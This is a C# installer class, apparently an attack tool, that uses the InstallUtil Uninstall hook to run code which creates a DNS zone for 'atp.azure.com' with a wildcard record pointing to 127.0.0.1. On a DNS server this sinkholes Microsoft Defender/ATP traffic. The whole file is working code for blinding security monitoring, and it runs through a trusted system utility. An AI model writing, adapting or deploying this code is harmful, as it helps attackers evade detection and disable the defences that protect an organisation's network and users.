// DnsZonePoisonerInstaller_Debug.cs
using System;
using System.ComponentModel;
using System.Configuration.Install;
using System.IO;
using System.Management;

namespace DnsManagement
{
    [RunInstaller(true)]
    public class DnsZonePoisonerInstaller : Installer
    {
        public override void Uninstall(System.Collections.IDictionary savedState)
        {
            string logPath = @"C:\Windows\Temp\dns_poison_log.txt";
            try
            {
                CreateDnsZoneAndWildcard(logPath);
            }
            catch (Exception ex)
            {
                string msg = DateTime.Now + " - ERROR: " + ex.ToString() + Environment.NewLine;
                File.AppendAllText(logPath, msg);
                throw;  // Let it bubble up so InstallUtil shows the error
            }
        }

        private void CreateDnsZoneAndWildcard(string logPath)
        {
            const string zoneName = "atp.azure.com";
            const string dataFileName = "atp.azure.com.dns";
            const string ipAddress = "127.0.0.1";
            const uint ttl = 3600;

            File.AppendAllText(logPath, DateTime.Now + " - Starting zone creation..." + Environment.NewLine);

            var scope = new ManagementScope("\\\\.\\root\\MicrosoftDNS");
            scope.Connect();

            var zoneClass = new ManagementClass(scope, new ManagementPath("MicrosoftDNS_Zone"), null);
            var zoneParams = zoneClass.GetMethodParameters("CreateZone");

            zoneParams["ZoneName"] = zoneName;
            zoneParams["ZoneType"] = 0u;
            zoneParams["DsIntegrated"] = false;
            zoneParams["DataFileName"] = dataFileName;

            var zoneOut = zoneClass.InvokeMethod("CreateZone", zoneParams, null);
            uint zoneRet = (uint)zoneOut["ReturnValue"];
            File.AppendAllText(logPath, DateTime.Now + " - CreateZone ReturnValue: " + zoneRet + Environment.NewLine);

            if (zoneRet != 0)
                throw new Exception("CreateZone failed with ReturnValue " + zoneRet);

            var recordClass = new ManagementClass(scope, new ManagementPath("MicrosoftDNS_AType"), null);
            var recordParams = recordClass.GetMethodParameters("CreateInstanceFromPropertyData");

            recordParams["DnsServerName"] = Environment.MachineName;
            recordParams["ContainerName"] = zoneName;
            recordParams["OwnerName"] = "*." + zoneName;
            recordParams["RecordClass"] = 1u;
            recordParams["TTL"] = ttl;
            recordParams["IPAddress"] = ipAddress;

            var recordOut = recordClass.InvokeMethod("CreateInstanceFromPropertyData", recordParams, null);
            uint recordRet = (uint)recordOut["ReturnValue"];
            File.AppendAllText(logPath, DateTime.Now + " - CreateRecord ReturnValue: " + recordRet + Environment.NewLine);

            if (recordRet != 0)
                throw new Exception("CreateRecord failed with ReturnValue " + recordRet);

            File.AppendAllText(logPath, DateTime.Now + " - SUCCESS: Zone and record created." + Environment.NewLine);
        }
    }
}